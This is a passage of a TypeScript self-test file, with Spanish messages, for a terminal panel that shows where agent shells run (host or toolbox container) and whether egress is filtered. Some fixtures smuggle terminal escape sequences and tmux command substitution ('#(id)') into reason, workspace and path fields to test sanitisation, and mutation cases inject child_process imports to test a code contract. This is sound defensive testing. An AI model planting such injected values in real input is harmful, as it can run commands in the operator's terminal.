    ok(JSON.stringify(placesToProbe(os, [os, tbA, tbA, os, tbB])) === JSON.stringify([os, tbA, tbB]) && JSON.stringify(placesToProbe(tbA, [os])) === JSON.stringify([tbA, os]) && JSON.stringify(placesToProbe(os, [])) === JSON.stringify([os]), "REQ-TBX-011: la lista consulta el lugar vigente más cada lugar distinto de las shells propias, una vez cada uno");
    const shells = [{ name: "a", place: os }, { name: "a", place: tbA }, { name: "b", place: tbA }];
    ok(JSON.stringify(otherPlaceShells(shells, "a", os).map((s) => s.place)) === JSON.stringify([tbA]) && otherPlaceShells(shells, "a", tbA).length === 1 && otherPlaceShells(shells, "b", tbA).length === 0 && otherPlaceShells(shells, "zz", os).length === 0 && otherPlaceShells(shells, "b", os).length === 1, "REQ-TBX-011: un nombre se rehúsa sólo frente a una shell propia con ese nombre en OTRO lugar");
  }

  // ── spec 014: el bloque «ejecución» del overlay (REQ-TUI-028) ──
  {
    req("REQ-TUI-028");
    const pr = policyRows("default", [], 0), vw = viewRows(true), nSel = pr.length + vw.length;
    const IN = (o: Partial<ExecInput>): ExecInput => ({ mode: "os", state: null, reason: "", workspace: "acme", ...o });
    const base = policyOverlayBody(pr, vw, 1);
    const eRow = execRow(IN({}));
    const withE = policyOverlayBody(pr, vw, 1, eRow);
    const execStart = withE.findIndex((l) => /^  ejecución \(dónde nacen las shells · no es una autorización\)$/.test(l));
    ok(J0(policyOverlayBody(pr, vw, 1, undefined)) === J0(base) && !base.some((l) => /ejecución/.test(l)) && base.length === 22, "REQ-TUI-028: sin el argumento de vista el cuerpo es el de siempre (sin bloque «ejecución»)");
    ok(J0([...withE.slice(0, execStart - 1), ...withE.slice(execStart + 2)]) === J0(base) && withE[execStart - 1] === "" && execStart > withE.findIndex((l) => /vista \(no es una autorizaci/.test(l)), "REQ-TUI-028: con la vista, el bloque se suma tras «vista», con una línea en blanco y su encabezado, y no cambia nada más");
    ok(withE[execStart + 1].trim() === "os" && !/\[[ x]\]/.test(withE[execStart + 1]), "REQ-TUI-028: una sola fila, sin casilla");
    const bodyX = policyOverlayBody(pr, vw, nSel, eRow);
    ok(bodyX.filter((l) => l.includes("›")).length === 1 && bodyX.find((l) => l.includes("›")) === "  › os" && bodyX.some((l) => l.includes(eRow.hint)) && !bodyX.some((l) => l.includes(pr[1].hint)), "REQ-TUI-028: seleccionada la fila, la marca y la pista son las suyas");
    ok(!withE.some((l) => l.includes(eRow.hint)) && withE.filter((l) => l.includes("›")).length === 1, "REQ-TUI-028: seleccionada otra fila, la pista de ejecución no se muestra");
    ok(!policyRows("default", [], 0).some((r) => /ejec|exec/i.test(r.key + r.label)) && !viewRows(true).some((r) => /ejec|exec/i.test(r.key + r.label)), "REQ-TUI-028: la fila no es una autorización ni una fila de vista (policyRows y viewRows no la tienen): `c` no tiene qué limpiar");
    // acción de la fila por estado
    const A = (o: Partial<ExecInput>) => execRow(IN(o));
    ok(A({}).action === "to-toolbox" && A({}).label === "os" && /pasar a toolbox/.test(A({}).hint), "REQ-TUI-028: os → pide pasar a toolbox");
    ok(A({ mode: "toolbox", state: "lista" }).action === "to-os" && A({ mode: "toolbox", state: "lista" }).label === "toolbox · lista" && /volver a os/.test(A({ mode: "toolbox", state: "lista" }).hint), "REQ-TUI-028: toolbox lista → pide volver a os");
    const cae = A({ mode: "toolbox", state: "caída", reason: "sin imagen" });
    ok(cae.action === "retry" && cae.label === "toolbox · caída · sin imagen" && /reintentar/.test(cae.hint) && /\/gekko-toolbox off/.test(cae.hint), "REQ-TUI-028: toolbox caída → reintentar (sigue en toolbox) y la pista manda a /gekko-toolbox off para ir a os");
    const lev = A({ mode: "toolbox", state: "levantando" });
    ok(lev.action === "none" && lev.label === "toolbox · levantando" && /espera/.test(lev.hint), "REQ-TUI-028: toolbox levantando → sin acción, la pista dice que se espere");
    for (const o of [{}, { mode: "toolbox", state: "lista" }, { mode: "toolbox", state: "caída", reason: "x" }] as Partial<ExecInput>[]) {
      const n = A({ ...o, workspace: null });
      ok(n.action === "none" && /sal de Pi/.test(n.hint) && /lanzador/.test(n.hint), `REQ-TUI-028: sin workspace (${J0(o)}) no hay acción y la pista dice cómo crear uno`);
    }
    const hostileReason = "boom\x1b[2J\x1b]0;pwn\x07\n#[bg=red]#(id)\r" + "z".repeat(400);
    for (const width of [40, 70]) {
      const h = A({ mode: "toolbox", state: "caída", reason: hostileReason }), line = policyOverlayBody(pr, vw, nSel, execRow(IN({ mode: "toolbox", state: "caída", reason: hostileReason }), width)).find((l) => l.includes("toolbox · caída"))!;
      ok(!/[\x00-\x1f\x7f-\x9f]/.test(h.label) && !/#[\[(]/.test(h.label) && !/[\x00-\x1f\x7f-\x9f]/.test(line) && vlen(line) <= width && line.includes("…"), `REQ-TUI-028: el motivo hostil sale sin controles ni estilo de tmux y cortado al ancho (${width})`);
    }
    // confirmación
    const CI = (o: Partial<ExecConfirmInput>): ExecConfirmInput => ({ action: "to-toolbox", workspace: "acme", container: "gekko-tb-acme", realDir: "/home/op/Gekko/engagements/acme", dirIsSymlink: false, vpn: false, plan: "create", hostShells: 0, ...o });
    const txt = (o: Partial<ExecConfirmInput>) => execConfirmLines(CI(o)).lines.join("\n");
    for (const [plan, word] of [["create", "CREARÁ"], ["start", "ARRANCARÁ"], ["adopt", "ADOPTARÁ"]] as const) {
      const c = execConfirmLines(CI({ plan }));
      ok(c.canConfirm && c.lines.join("\n").includes(word) && ["create", "start", "adopt"].filter((p) => p !== plan).every((p) => !c.lines.join("\n").match(new RegExp({ create: "CREARÁ", start: "ARRANCARÁ", adopt: "ADOPTARÁ" }[p]!))), `REQ-TUI-028: hacia toolbox con plan ${plan} dice ${word} (y sólo eso) y acepta s`);
    }
    ok(["acme", "gekko-tb-acme", "/home/op/Gekko/engagements/acme"].every((x) => txt({}).includes(x)), "REQ-TUI-028: hacia toolbox nombra el workspace, el contenedor y la ruta real que se monta");
    ok(/VPN\s+no/.test(txt({})) && !/\.ovpn/.test(txt({})) && /VPN\s+sí/.test(txt({ vpn: true })) && /mismo \.ovpn en dos túneles/.test(txt({ vpn: true })) && txt({ vpn: true }).split("\n").filter((l) => /\.ovpn/.test(l) && !/GEKKO_OVPN/.test(l)).length === 1, "REQ-TUI-028: dice si lleva VPN y, con VPN, una línea de aviso contra dos túneles con el mismo .ovpn");
    const unk = execConfirmLines(CI({ plan: "unknown" }));
    ok(!unk.canConfirm && /comprobando/.test(unk.lines.join("\n")) && /s no disponible|s no se acepta/.test(unk.lines.join("\n")) && !/s confirma/.test(unk.lines.join("\n")), "REQ-TUI-028: mientras el plan es desconocido dice que lo comprueba y no ofrece s");
    const sym = execConfirmLines(CI({ dirIsSymlink: true }));
    ok(!sym.canConfirm && /enlace simbólico/.test(sym.lines.join("\n")) && !/s confirma/.test(sym.lines.join("\n")), "REQ-TUI-028: un directorio que es enlace simbólico se dice y no ofrece s");
    ok(!execConfirmLines(CI({ realDir: null })).canConfirm, "REQ-TUI-028: sin ruta real resuelta no se acepta s");
    const longDir = "/" + "d".repeat(40) + "/" + "e".repeat(40) + "/engagements/acme", cl = execConfirmLines(CI({ realDir: longDir }), 50);
    ok(cl.lines.join("").replace(/\s/g, "").includes(longDir.replace(/\s/g, "")) && cl.lines.every((l) => vlen(l) <= 50), "REQ-TUI-028: una ruta larga se parte en filas y se ve entera (cada fila cabe en el ancho)");
    const ret = execConfirmLines(CI({ action: "retry", plan: "adopt" }));
    ok(ret.canConfirm && /Reintentar/.test(ret.lines[0]) && /sigue en toolbox/.test(ret.lines[0]) && ret.lines.join("\n").includes("gekko-tb-acme"), "REQ-TUI-028: reintentar usa la misma confirmación que hacia toolbox");
    const toOs = execConfirmLines(CI({ action: "to-os", plan: "unknown", realDir: null }));
    ok(toOs.canConfirm && /nacen en el host/.test(toOs.lines.join("\n")) && /bloqueo de `bash`/.test(toOs.lines.join("\n")) && /deja de aplicar/.test(toOs.lines.join("\n")) && !/VPN|CREAR|ADOPT/.test(toOs.lines.join("\n")), "REQ-TUI-028: hacia os dice que las shells nuevas nacen en el host y que el bloqueo de bash deja de aplicar, y acepta s sin esperar nada");
    // spec 059: con el enrutamiento de os en pie (workspace + tmux u opt-in), la confirmación hacia os dice que el bloqueo SIGUE.
    const toOsRouted = execConfirmLines(CI({ action: "to-os", plan: "unknown", realDir: null, osBashRouting: true }));
    ok(toOsRouted.canConfirm && /nacen en el host/.test(toOsRouted.lines.join("\n")) && /bloqueo de `bash` sigue/.test(toOsRouted.lines.join("\n")) && /session_\*/.test(toOsRouted.lines.join("\n")) && !/deja de aplicar/.test(toOsRouted.lines.join("\n")), "059: hacia os, con el enrutamiento activo, dice que el bloqueo de bash sigue en pie y acepta s");
    ok(execConfirmLines(CI({ action: "to-os", plan: "unknown", realDir: null, osBashRouting: false })).lines.join("\n").includes("deja de aplicar"), "059: sin enrutamiento (sin tmux ni opt-in) el texto viejo se mantiene");
    const hostWarn = (o: Partial<ExecConfirmInput>) => execConfirmLines(CI(o)).lines.filter((l) => /en el host/.test(l) && /siguen activas/.test(l));
    ok(hostWarn({ hostShells: 2 }).length === 1 && /2 shells en el host/.test(hostWarn({ hostShells: 2 })[0]) && /1 shell en el host/.test(hostWarn({ hostShells: 1 })[0] ?? "")
       && hostWarn({ action: "retry", plan: "adopt", hostShells: 3 }).length === 1 && hostWarn({}).length === 0
       && hostWarn({ action: "to-os", plan: "unknown", hostShells: 2 }).length === 0 && execConfirmLines(CI({ hostShells: 2 })).canConfirm,
       "REQ-TUI-028: hacia toolbox o al reintentar, con shells abiertas en el host, avisa cuántas siguen activas (sin aviso con 0 ni hacia os; no bloquea s)");
    const hostileC = execConfirmLines(CI({ workspace: "a\x1b[2Jb\nc", container: "gekko-tb-#[bg=red]\x07", realDir: "/x/\x1b]0;pwn\x07/#(id)\n/y", plan: "adopt" }), 60);
    ok(hostileC.lines.every((l) => !/[\x00-\x1f\x7f-\x9f]/.test(l) && !/#[\[(]/.test(l) && vlen(l) <= 60), "REQ-TUI-028: lo que viene de docker o del disco sale sin controles ni estilo de tmux y cabe en el ancho");
    ok(["s", "S"].every((k) => execStepKey(k, true) === "confirm"), "REQ-TUI-028: sólo `s` y `S` confirman");
    ok(["n", "N", "\r", "\n", "\x1b", "q", " ", "y", "ss", "sí", "", "\x1b[A", "enter"].every((k) => execStepKey(k, true) === "close" && execStepKey(k, false) === "close"), "REQ-TUI-028: cualquier otra tecla cierra, sepa o no el plan");
    ok(execStepKey("s", false) === "wait" && execStepKey("S", false) === "wait", "REQ-TUI-028: `s` sin poder confirmar (plan por conocer, enlace) no confirma ni cierra");
  }

  // ── spec 014: rail y barra muestran, no cambian (REQ-TUI-029) ──
  {
    req("REQ-TUI-029");
    const TH2: RailTheme = {}, U2: PanelUi = { open: {} }, rt = newRuntime(0);
    const st = (mode: string | null | undefined, e?: Partial<typeof rt.exec>, run = rt) => { run.exec = { state: null, reason: "", ...e }; return buildPanelState(run, mode === undefined ? {} : { execMode: mode }, 1000); };
    const guardRows = (s: PanelState) => s.cards[0].rows.map((r) => `${r.label}|${r.value}`);
    const noExec = st(undefined);
    ok(!("exec" in noExec) && !guardRows(noExec).some((r) => r.startsWith("ejecución")) && !renderBar(noExec, 120, false).includes("exec"), "REQ-TUI-029: sin `execMode` el estado no trae `exec`, ni fila ni segmento (como hoy)");
    ok(J0(buildPanelState(rt, { execMode: "otra cosa" }, 1000)) === J0(noExec) && J0(buildPanelState(rt, { execMode: null }, 1000)) === J0(noExec), "REQ-TUI-029: un modo desconocido o null tampoco dibuja nada");
    const sOs = st("os"), sLista = st("toolbox", { state: "lista" }), sLev = st("toolbox", { state: "levantando" }), sCae = st("toolbox", { state: "caída", reason: "no hay imagen" });
    ok(J0(sOs.exec) === J0({ mode: "os", state: null, reason: "" }) && guardRows(sOs).includes("ejecución|os"), "REQ-TUI-029: os → fila `ejecución os` en la card GUARD");
    ok(guardRows(sLista).includes("ejecución|toolbox · lista") && guardRows(sLev).includes("ejecución|toolbox · levantando") && guardRows(sCae).includes("ejecución|toolbox · caída · no hay imagen"), "REQ-TUI-029: toolbox lleva su estado en la fila y, en caída, el motivo");
    ok(guardRows(st("toolbox", { state: null })).includes("ejecución|toolbox · caída · estado sin determinar"), "REQ-TUI-029: toolbox sin estado conocido se publica `caída`, nunca `lista`");
    ok(sOs.cards[0].rows.length === noExec.cards[0].rows.length + 1 && sOs.cards[0].rows[0].label === "guard", "REQ-TUI-029: la fila se suma a GUARD sin quitar nada y la fila `guard` sigue primera");
    const segOf = (s: PanelState, rail: boolean, w = 160) => renderBar(s, w, rail).split(" · ").filter((x) => /^exec /.test(x));
    ok(J0(segOf(sOs, true)) === J0(["exec os"]) && J0(segOf(sLista, false)) === J0(["exec toolbox lista"]) && J0(segOf(sCae, true)) === J0(["exec toolbox caída"]) && J0(segOf(sLev, true)) === J0(["exec toolbox levantando"]), "REQ-TUI-029: la barra lleva un segmento `exec os` o `exec toolbox <estado>`, con y sin rail, sin el motivo");
    // spec 030 (AC9): el operador ve si la salida del contenedor está filtrada, y con cuántas entradas del scope.
    const withN = (n: unknown) => { rt.exec = { state: "lista", reason: "" }; return guardRows(buildPanelState(rt, { execMode: "toolbox", egressCount: n as number }, 1000)); };
    ok(withN(3).includes("salida|filtrada · 3 en scope") && withN(0).includes("salida|filtrada · 0 en scope"), "030-AC9: toolbox lista → fila `salida filtrada · N en scope` con el conteo que publica el guard");
    ok([undefined, null, -1, 1.5, "3; x", NaN].every((n) => withN(n).includes("salida|filtrada · ? en scope")), "030-AC9: sin conteo, o con uno que no es un entero ≥ 0, la fila dice `?`: no inventa un número ni copia texto");
    ok(guardRows(sCae).includes("salida|sin confirmar") && !guardRows(sCae).some((r) => /filtrada/.test(r)) && guardRows(st("toolbox", { state: null })).includes("salida|sin confirmar"), "030-AC9: en caída (o sin estado) la fila dice `sin confirmar`, nunca `filtrada`");
    ok(!guardRows(sOs).some((r) => r.startsWith("salida")) && !guardRows(sLev).some((r) => r.startsWith("salida")) && !guardRows(noExec).some((r) => r.startsWith("salida")), "030-AC9: en os, en levantando y sin modo no hay fila `salida`: no se afirma un filtro que no existe");
    const outSeg = (s: PanelState, rail: boolean) => renderBar(s, 200, rail).split(" · ").filter((x) => /^salida /.test(x));
    ok(J0(outSeg(sLista, true)) === J0(["salida filtrada"]) && J0(outSeg(sLista, false)) === J0(["salida filtrada"]) && J0(outSeg(sCae, false)) === J0(["salida sin confirmar"]) && outSeg(sOs, false).length === 0 && outSeg(sLev, false).length === 0, "030-AC9: la barra lleva `salida filtrada` o `salida sin confirmar` en toolbox, y nada en os ni en levantando");
    ok([24, 30, 44, 52, 60, 80].every((w) => [true, false].every((rail) => { const bar = renderBar(sLista, w, rail); return vlen(bar) <= w && bar.includes("DEFAULT") && (rail || bar.includes("guard ON")); })) && renderBar(sLista, 80, false).includes("exec toolbox lista · salida filtrada"), "030-AC9: el segmento nunca desborda ni desplaza a guard y modo en una barra angosta; a 80 columnas entran `exec` y `salida`");
    const narrow = renderBar(sLista, 24, false);
    ok(narrow.includes("DEFAULT") && narrow.includes("guard") === renderBar(sLista, 24, false).includes("guard") && vlen(renderBar(sLista, 40, true)) <= 40, "REQ-TUI-029: el segmento cede ante guard y modo en una barra angosta");
    const hostile = "x\x1b[2J\x1b]0;pwn\x07\n#[bg=red]" + "k".repeat(300) + " password=Winter2026";
    const sH = st("toolbox", { state: "caída", reason: hostile });
    const lnH = renderRail(sH, 36, 60, TH2, U2, 1000).lines, exLine = lnH.find((l) => l.includes("ejecución"))!;
    ok(!/[\x00-\x1f\x7f-\x9f]/.test(exLine) && !/#[\[(]/.test(JSON.stringify(sH.exec)) && vlen(exLine) <= 36 && exLine.includes("…") && !JSON.stringify(sH).includes("Winter2026") && (sH.exec!.reason.length <= 160), "REQ-TUI-029: el motivo hostil de caída sale sin controles ni estilo, redactado en la fila, acotado en el estado y recortado al ancho de la card");
    // lector
    const parseOk = (s: unknown) => parsePanelState(JSON.stringify(s));
    ok([sOs, sLista, sCae, noExec].every((s) => parseOk(s).ok), "REQ-TUI-029: el lector acepta os, toolbox con cada estado y un archivo sin `exec` (versión vieja)");
    const mut = (f: (s: any) => void) => { const s = JSON.parse(JSON.stringify(sLista)); f(s); return parseOk(s).ok; };
    ok([(s: any) => { s.exec = null; }, (s: any) => { s.exec = "toolbox"; }, (s: any) => { s.exec.mode = "host"; }, (s: any) => { s.exec.state = "rota"; }, (s: any) => { s.exec.state = null; },
      (s: any) => { s.exec.reason = 7; }, (s: any) => { delete s.exec.reason; }, (s: any) => { s.exec = { mode: "os", state: "lista", reason: "" }; }, (s: any) => { s.exec = []; }].every((f) => !mut(f)),
      "REQ-TUI-029: el lector rechaza un `exec` que no es {mode os|toolbox, state coherente, reason string}");
    const sP = JSON.parse(JSON.stringify(sLista)); sP.exec = { mode: "toolbox", state: "lista", reason: "" };
    ok(parseOk(sP).ok && parseOk({ ...sP, exec: undefined }).ok, "REQ-TUI-029: `exec` ausente o con la forma válida se acepta");
    // lugar de cada shell
    const rtS = newRuntime(0), ID = "a".repeat(64);
    registerShell(rtS.shells, { name: "viejo", serverId: "s", sessionId: "$1", paneId: "%1", piSessionId: "p", owner: "gekko-session", createdAt: 1, lastInteraction: 1 });
    registerShell(rtS.shells, { name: "host", serverId: "s", sessionId: "$2", paneId: "%2", piSessionId: "p", owner: "gekko-session", createdAt: 1, lastInteraction: 1, place: { mode: "os" } });
    registerShell(rtS.shells, { name: "tb", serverId: "s", sessionId: "$3", paneId: "%3", piSessionId: "p", owner: "gekko-session", createdAt: 1, lastInteraction: 1, place: { mode: "toolbox", container: ID } });
    registerShell(rtS.shells, { name: "raro", serverId: "s", sessionId: "$4", paneId: "%4", piSessionId: "p", owner: "gekko-session", createdAt: 1, lastInteraction: 1, place: { mode: "toolbox", container: "gekko-tb-x" } });
    ok(J0(rtS.shells.shells[2].place) === J0({ mode: "toolbox", container: ID }) && rtS.shells.shells[0].place === undefined, "REQ-TUI-029: `registerShell` conserva el lugar tal cual (y deja sin él a las entradas viejas)");
    const shRows = buildPanelState(rtS, {}, 1).cards.find((c) => c.id === "shells")!.rows.map((r) => `${r.label}|${r.value}`);
    ok(J0(shRows) === J0(["viejo|open", "host|open", "tb|open · toolbox", "raro|open · lugar ?"]), "REQ-TUI-029: la card SHELLS dice dónde vive cada shell: nada para os o ausente, `toolbox`, y `lugar ?` si el lugar está mal formado");
    ok(J0(validPlace({ mode: "os" })) === J0({ mode: "os" }) && J0(validPlace({ mode: "toolbox", container: ID })) === J0({ mode: "toolbox", container: ID }) && J0(validPlace({ mode: "toolbox" })) === J0({ mode: "toolbox" }), "REQ-TUI-029: validPlace acepta os, toolbox con ID y toolbox sin ID");
    ok([null, undefined, "os", [], {}, { mode: "host" }, { mode: "os", container: ID }, { mode: "toolbox", container: ID.toUpperCase() }, { mode: "toolbox", container: "a".repeat(63) }, { mode: "toolbox", container: 7 }].every((v) => validPlace(v) === null), "REQ-TUI-029: validPlace rechaza lo que no es un lugar bien formado");
    // panelTick: la función es opcional
    const seen: string[] = [];
    const io: PanelIo = { theme: () => ({ appearance: "dark", noColor: false, roles: {} }), ledger: () => null, gitRefresh: () => {}, git: () => null, compaction: () => false, workspace: () => null, reportUrl: () => null,
      usage: () => ({ pct: null, window: null, model: "m", branch: "b" }), write: () => {}, mountBar: () => {} };
    rt.exec = { state: "lista", reason: "" };
    ok(!("exec" in panelTick(true, io, rt, 1)!), "REQ-TUI-029: un `io` sin `execMode` (el guard antes de cablearlo) publica sin `exec`");
    const t2 = panelTick(true, { ...io, execMode: () => { seen.push("execMode"); return "toolbox"; } }, rt, 2)!;
    ok(t2.exec?.state === "lista" && seen.length === 1 && panelTick(false, { ...io, execMode: () => { seen.push("x"); return "os"; } }, rt, 3) === null && seen.length === 1, "REQ-TUI-029: con `execMode` el tick lo publica; sin TUI no lo invoca");
    // el rail no puede cambiar nada (AC2): contrato por texto con mutaciones
    const sbText = readFileSync(join(import.meta.dirname, "gekko-sidebar.mjs"), "utf-8");
    ok(J0(railViolations(sbText)) === "[]", "REQ-TUI-029: el texto real de gekko-sidebar.mjs cumple el contrato (sólo fs/path y gekko-panel.ts; sólo escribe .alive y panel.ui.json; ni docker ni archivo de modo)");
    const mutations: [string, (t: string) => string][] = [
      ["importa child_process", (t) => `import { execFileSync } from "node:child_process";\n${t}`],
      ["importa un módulo del workspace", (t) => `import { writeExecMode } from "./gekko-workspace.ts";\n${t}`],
      ["importa otro módulo de node", (t) => `import net from "node:net";\n${t}`],
      ["importa otra función de fs", (t) => t.replace('unlinkSync }', 'unlinkSync, appendFileSync }')],
      ["require dinámico", (t) => `${t}\nconst cp = require("node:child_process");`],
      ["import dinámico", (t) => `${t}\nawait import("node:child_process");`],
      ["escribe el archivo de modo", (t) => `${t}\nwriteFileSync(join(dirname(PATH), "exec"), "os");`],
      ["escribe el archivo de modo por una variable", (t) => `${t}\nconst MODE = join(dirname(PATH), "..", "exec");\nwriteFileSync(MODE, "toolbox");`],
      ["escribe otro archivo", (t) => `${t}\nwriteFileSync(PATH, "{}");`],
      ["renombra sobre otro archivo", (t) => `${t}\nrenameSync(UI_PATH + ".tmp", PATH);`],
      ["borra otro archivo", (t) => `${t}\nunlinkSync(PATH);`],
      ["invoca docker", (t) => `${t}\nprocess.binding("spawn_sync");\nconst d = "docker";`],
      ["lee el modo de la tubería de Pi", (t) => `${t}\nconst m = process.env.GEKKO_EXEC;`],
      ["mueve la ruta del latido", (t) => t.replace('PATH + ".alive"', 'join(dirname(PATH), "exec")')],
    ];
    for (const [name, mutate] of mutations) {
      const mutated = mutate(sbText);
      ok(mutated !== sbText && railViolations(mutated).length > 0, `REQ-TUI-029: contrato del rail con mutación — ${name} — hace aparecer una violación`);
    }
  }

  egress052PanelCases(req, ok);

  req("REQ-TG-001");
  const telegramNotify = spawnSync(process.execPath, ["--experimental-strip-types", "--test", join(root, "toolbox", "gekko-notify.test.ts")], { encoding: "utf8", timeout: 180_000 });
  ok(telegramNotify.status === 0 && /^# pass [1-9]/m.test(String(telegramNotify.stdout ?? "")), `Telegram notificador, estado y avisos sin aprobación cableada (${String(telegramNotify.stdout ?? "").split("\n").filter((l) => /^# (pass|fail)/.test(l)).join(" ")})`);
  req("REQ-TG-002");
  const telegramApproval = spawnSync(process.execPath, ["--experimental-strip-types", "--test", join(root, "toolbox", "gekko-approval.test.ts"), join(root, "toolbox", "gekko-approval-client.test.ts")], { encoding: "utf8", timeout: 120_000 });
  ok(telegramApproval.status === 0 && /^# pass [1-9]/m.test(String(telegramApproval.stdout ?? "")), `Telegram autenticación de PIN, elegibilidad y cliente local (${String(telegramApproval.stdout ?? "").split("\n").filter((l) => /^# (pass|fail)/.test(l)).join(" ")})`);
  req("REQ-TG-003");
  const telegramSetup = spawnSync(process.execPath, ["--experimental-strip-types", "--test", "--test-name-pattern=^085 S2", join(root, "toolbox", "gekko-notify.test.ts")], { encoding: "utf8", timeout: 120_000 });
  ok(telegramSetup.status === 0 && /^# pass [1-9]/m.test(String(telegramSetup.stdout ?? "")), `Telegram setup reanudable y sin eco (${String(telegramSetup.stdout ?? "").split("\n").filter((l) => /^# (pass|fail)/.test(l)).join(" ")})`);
  req("REQ-TG-004");
  const telegramActivation = spawnSync(process.execPath, ["--experimental-strip-types", "--test", "--test-name-pattern=^S3", join(root, "toolbox", "gekko-notify.test.ts"), join(root, "toolbox", "gekko-workspace.test.ts")], { encoding: "utf8", timeout: 120_000 });
  ok(telegramActivation.status === 0 && /^# pass [1-9]/m.test(String(telegramActivation.stdout ?? "")), `Telegram activación por workspace y daemon desacoplado (${String(telegramActivation.stdout ?? "").split("\n").filter((l) => /^# (pass|fail)/.test(l)).join(" ")})`);
  const telegramContract = spawnSync(process.execPath, ["--experimental-strip-types", "--test", join(root, "toolbox", "telegram-port-contract.test.ts")], { encoding: "utf8", timeout: 120_000 });
  ok(telegramContract.status === 0 && /^# pass [1-9]/m.test(String(telegramContract.stdout ?? "")), `Telegram mantiene el contrato de frontera y seguridad (${String(telegramContract.stdout ?? "").split("\n").filter((l) => /^# (pass|fail)/.test(l)).join(" ")})`);
  req("REQ-TG-005");
  const telegramUi = spawnSync(process.execPath, ["--experimental-strip-types", "--test", join(root, "toolbox", "gekko-telegram-ui.test.ts")], { encoding: "utf8", timeout: 120_000,
    env: Object.fromEntries(Object.entries(process.env).filter(([k]) => k !== "GEKKO_GUARD_SELFTEST")) });
  ok(telegramUi.status === 0 && /^# pass [1-9]/m.test(String(telegramUi.stdout ?? "")), `Telegram TUI: gesto local por workspace, ensure, rechazo sin TUI e indicador (${String(telegramUi.stdout ?? "").split("\n").filter((l) => /^# (pass|fail)/.test(l)).join(" ")})`);
  req("REQ-TG-006");
  const telegramApprovalBroker = spawnSync(process.execPath, ["--experimental-strip-types", "--test", join(root, "toolbox", "gekko-telegram-approval.test.ts")], { encoding: "utf8", timeout: 120_000 });
  ok(telegramApprovalBroker.status === 0 && /^# pass [1-9]/m.test(String(telegramApprovalBroker.stdout ?? "")), `Telegram TUI: broker de aprobación, carrera local/remota y socket autenticado (${String(telegramApprovalBroker.stdout ?? "").split("\n").filter((l) => /^# (pass|fail)/.test(l)).join(" ")})`);
  req("REQ-TG-007");
  const telegramApprovalWiring = spawnSync(process.execPath, ["--experimental-strip-types", "--test", join(root, "toolbox", "gekko-telegram-ui.test.ts"), join(root, "toolbox", "gekko-telegram-approval-e2e.test.ts")], { encoding: "utf8", timeout: 120_000,
    env: Object.fromEntries(Object.entries(process.env).filter(([k]) => k !== "GEKKO_GUARD_SELFTEST")) });
  ok(telegramApprovalWiring.status === 0 && /^# pass [1-9]/m.test(String(telegramApprovalWiring.stdout ?? "")), `Telegram TUI: aprobación conectada al guard, revalidación y e2e (${String(telegramApprovalWiring.stdout ?? "").split("\n").filter((l) => /^# (pass|fail)/.test(l)).join(" ")})`);

  const miss = missingAcs(acCounts, EXPECTED_008_ACS);
  if (miss.length) { console.error("FAIL [panel]: ACs 008 esperados sin casos:", miss.map((n) => `AC${n}`).join(",")); bad++; }
  console.log("gekko-panel 008 casos por AC: " + (EXPECTED_008_ACS.map((n) => `AC${n}=${acCounts.get(n) ?? 0}`).join(" ") || "(ninguno)"));

  if (bad) console.error(`\ngekko-panel selftest: ${bad} FAILED`);
  else console.log("gekko-panel selftest: all passed");
  return bad;
}

if (process.env.GEKKO_PANEL_SELFTEST) process.exitCode = runPanelSelftest() ? 1 : 0;

// Spec 052 (salida a internet en rail, barra y overlay /gekko-policy). Función propia al final.
import { egressRow, egressConfirmLines } from "./gekko-panel.ts";
function egress052PanelCases(req: (id: string) => void, ok: (c: boolean, m: string) => void): void {
  const J = JSON.stringify;
  req("REQ-TUI-029");
  const rt = newRuntime(0);
  rt.exec = { state: "lista", reason: "" };
  const sInet = buildPanelState(rt, { execMode: "toolbox", egressCount: 2, egressMode: "internet" }, 1000);
  const sScope = buildPanelState(rt, { execMode: "toolbox", egressCount: 2, egressMode: "scope" }, 1000);
  const sLegacy = buildPanelState(rt, { execMode: "toolbox", egressCount: 2 }, 1000);
  const gRow = (s: PanelState) => s.cards[0].rows.find((r) => r.label === "salida");
  ok(sInet.exec?.egress === "internet" && gRow(sInet)?.role === "warn" && gRow(sInet)?.glyph === "!" && gRow(sInet)?.value === "internet (LAN bloq.)" && !gRow(sInet)!.value.includes("filtrada"), "052-AC9: toolbox lista + internet → fila salida en rol warn, glifo !, `internet (LAN bloq.)`, nunca filtrada");
  ok(gRow(sScope)?.role === "accent" && gRow(sScope)?.value === "filtrada · 2 en scope" && J(gRow(sScope)) === J(gRow(sLegacy)), "052-AC1: toolbox lista + scope conserva fila filtrada idéntica a la spec 030");
  ok(renderBar(sInet, 200, true).includes("salida internet") && renderBar(sInet, 200, false).includes("salida internet") && !renderBar(sInet, 200, false).includes("salida filtrada"), "052-AC9: la barra muestra `salida internet` en modo internet");
  ok(renderBar(sScope, 200, false).includes("salida filtrada"), "052-AC1: la barra sigue mostrando `salida filtrada` en modo scope");
  // En caída o levantando nunca afirma `internet`
  rt.exec = { state: "caída", reason: "lateral detenido" };
  const sDownInet = buildPanelState(rt, { execMode: "toolbox", egressMode: "internet" }, 1000);
  ok(gRow(sDownInet)?.role === "danger" && gRow(sDownInet)?.value === "sin confirmar" && renderBar(sDownInet, 200, false).includes("salida sin confirmar") && !renderBar(sDownInet, 200, false).includes("salida internet"), "052-AC9: en caída con egressMode=internet sigue diciendo `sin confirmar`, nunca `internet`");
  rt.exec = { state: "levantando", reason: "" };
  const sLevInet = buildPanelState(rt, { execMode: "toolbox", egressMode: "internet" }, 1000);
  ok(gRow(sLevInet) === undefined && !renderBar(sLevInet, 200, false).includes("salida"), "052-AC9: en levantando no muestra fila ni segmento de salida");
  const sOsInet = buildPanelState(rt, { execMode: "os", egressMode: "internet" }, 1000);
  ok(sOsInet.exec?.egress === undefined && gRow(sOsInet) === undefined, "052-AC9: en os no se publica exec.egress ni fila salida");
  rt.exec = { state: "lista", reason: "" };
  const sBadEgress = buildPanelState(rt, { execMode: "toolbox", egressMode: "invalid" }, 1000);
  ok(sBadEgress.exec?.state === "caída" && sBadEgress.exec?.reason === "GEKKO_EGRESS inválido" && gRow(sBadEgress)?.value === "sin confirmar", "052-AC1/AC9: un egressMode inválido fuerza estado caída (fail-closed) y salida sin confirmar");
  // parsePanelState acepta y rechaza exec.egress
  ok(parsePanelState(J(sInet)).ok && parsePanelState(J(sScope)).ok && parsePanelState(J(sLegacy)).ok, "052-AC9: parsePanelState acepta exec.egress scope, internet y ausente");
  const mut = (fn: (s: any) => void) => { const c = JSON.parse(J(sInet)); fn(c); return parsePanelState(J(c)).ok; };
